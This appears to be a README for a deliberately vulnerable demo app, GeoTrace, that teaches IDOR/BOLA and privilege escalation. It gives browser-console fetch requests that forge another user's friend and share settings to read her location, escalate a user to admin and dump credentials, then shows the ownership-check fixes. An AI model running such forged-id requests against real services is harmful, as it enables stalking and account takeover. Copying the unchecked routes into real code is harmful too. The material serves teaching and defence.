# GeoTrace &mdash; IDOR/BOLA & privilege escalation demo

- **`main`** &mdash; vulnerable build, for showing the attacks
- **`fixed`** &mdash; same app, with ownership checks added, for showing the fix

## Setup

```
npm install
cp .env.example .env   # then paste your Neon/Supabase DATABASE_URL into .env
npm run seed
npm run dev
```

The startup log says which database is in use
(`using postgres database` or `using json-file database`). Skip the `.env`
step to use the JSON file.

### Database

| table             | what a row means |
|-------------------|------------------|
| `users`           | one account: `id SERIAL`, username, password, display name, role, last lat/lng, `location_on` |
| `friendships`     | `(owner_id, friend_id)`: friend_id is on owner_id's friend list |
| `location_shares` | `(owner_id, viewer_id)`: owner_id shares live location with viewer_id |


- User ids are `SERIAL` (1, 2, 3, &hellip;) on purpose so the IDOR is easy to
  show. Random UUIDs would make ids harder to guess but would **not** fix the
  bug. Guessing an id is the easy part; the server still has to check
  ownership. The fix on `fixed` is the ownership check, not the id format.
- `server/db.js` does no authorization at all. It is the same file on both
  branches. All the vulnerable and fixed logic lives in `server/index.js`.

Demo accounts (seeded by `npm run seed`):

| username | password | role  | note |
|----------|----------|-------|------|
| alice    | alicepw  | user  | victim |
| bob      | bobpw    | user  | attacker |
| carol    | carolpw  | user  | bystander |
| root     | rootpw   | admin | the role Bob will escalate into |

## How the app is supposed to work

- Log in with your regular account
- Search for friends and add them
- Your profile lists your friends and lets you toggle, per-friend, whether you share your live location with them. A "Start sharing" button uses `navigator.geolocation.watchPosition` and streams your coordinates over a Socket.IO room named `location-<yourId>`
- Viewing a friend's page offers a "View live location" button, which (if that friend has shared with you) fetches their last known position and joins their Socket.IO room for live updates on a Leaflet map.

Every one of those actions is implemented as a normal REST call that takes
the acting user's id from the **URL path or request body**, e.g.
`POST /api/users/:id/friends`, `POST /api/users/:id/share`. On `main`, two
of those routes check that *someone* is logged in, but never check that the
id in the URL matches the id of the session making the call. That's the
bug, and it's the same shape as most real-world BOLA findings: a
correctly-written feature, with one missing comparison.

Importantly, the *read* side (`GET /api/users/:id/location`, and the
Socket.IO `join-location` handler) is **not** the vulnerability on either
branch &mdash; both correctly enforce the real business rule (you must be
the owner, or be both a friend of theirs and in their `sharingWith` list)
even on `main`. A true stranger who never touches Alice's account at all
is refused, and so is Bob if he's only done one of the two steps below.
The vulnerability is narrowly that the two *write* endpoints
(`/friends`, `/share`) let an attacker forge both halves of that rule
using someone else's id, so the honest-looking check on the read side ends
up being satisfied by forged data instead of a real friendship and a real
consent click.

Other notes:
- Passwords are stored and compared in plaintext on purpose, to keep the
  demo minimal &mdash; call this out separately from the IDOR/BOLA findings,
  it's a different vulnerability class (improper credential storage) and a
  real fix would hash with bcrypt/argon2.
- Session cookies are the unsigned default from `express-session` with a
  hardcoded secret; fine for a local demo, not for anything deployed.
  
# Horizontal attack
On a regular window, login as Alice. On an incognito, log in as Bob.

Paste in Bob's console:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{error: "This user has not shared their location with you"}`

Still in Bob's console: (notice the `1` in the URL is Alkice's ID, not Bob's)
```
fetch('/api/users/1/friends', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2 })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s full record back, now showing `"friends":[2]`

Check that it's still not enough on its own:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: still the "not shared" error

Force the share-toggle:
```
fetch('/api/users/1/share', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2, share: true })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s record now showing `"sharingWith":[2]`

Read Alice's location:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{lat: ..., lng: ..., locationOn: false}`

# Vertical attack

Change Bob's role to admin
```
fetch('/api/users/2', {
  method: 'PATCH',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ role: 'admin' })
}).then(r => r.json()).then(console.log)
```

Verify he can see everyone's credentials:
```
fetch('/api/admin/users?admin=true', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```

# Fixes
The REAL fix is this function:
```
function requireSelf(req, res, next) {
  if (Number(req.params.id) !== req.session.userId) {
    return res.status(403).json({ error: 'You can only do this for your own account' });
  }
  next();
}
```
The issue with the vulnerable build is that every route trusts `req.params.id / req.body.friendId` as the identity instead of checking it against `req.session.userId` to see who it actually is.

## Route by Route
### `GET /api/users/:id`  
```
app.get('/api/users/:id', requireLogin, ah(async (req, res) => {
  const u = await db.getUserById(req.params.id);
  if (!u) return res.status(404).json({ error: 'Not found' });
  if (Number(req.params.id) === req.session.userId) return res.json(u);
  res.json(publicUser(u));
}));
```
// the full private record of the user in :id is only
// accessible if the current session user is that person
// everyone else gets just the public fields only

Now returns only the full private record of the user in `:id` only if the current session user is that person. Everyone else's record just shows the public fields only. This stops the BOLA where any logged-in user could pull anyone's full record.

### `GET /api/users/:id/location`
```
app.get('/api/users/:id/location', requireLogin, ah(async (req, res) => {
  const u = await db.getUserById(req.params.id);
  if (!u) return res.status(404).json({ error: 'Not found' });
  const isOwner = Number(req.params.id) === req.session.userId;
  if (!isOwner && !canViewLocation(u, req.session.userId)) {
    return res.status(403).json({ error: 'This user has not shared their location with you' });
  }
  res.json({ lat: u.lat, lng: u.lng, locationOn: u.locationOn });
}));
```
Now, the location is only readable to the current session user if they are the one making the call OR by a friend that they explicitly shared their location with.

### `POST /api/users/:id/friends`
```
app.post('/api/users/:id/friends', requireLogin, requireSelf, ah(async (req, res) => {
  const owner = await db.addFriend(req.params.id, req.body.friendId);
  if (!owner) return res.status(404).json({ error: 'Not found' });
  res.json(owner);
}));
```
You can only add friends to your own list now.

### `POST /api/users/:id/share`
```
app.post('/api/users/:id/share', requireLogin, requireSelf, ah(async (req, res) => {
  const { friendId, share } = req.body || {};
  const owner = await db.getUserById(req.params.id);
  if (!owner) return res.status(404).json({ error: 'Not found' });
  if (!owner.friends.includes(Number(friendId))) {
    return res.status(400).json({ error: 'You can only share your location with a friend' });
  }
  const updated = await db.setSharing(req.params.id, friendId, !!share);
  res.json(updated);
}));

```
Only you can set your own sharing preferences (if you are the current session user).

### `GET /api/admin/users`
```
app.get('/api/admin/users', requireLogin, requireRole('admin'), ah(async (req, res) => {
  res.json(await db.getAllUsers());
}));
```
Now checks for the current session user's role instead of relying on the query flag.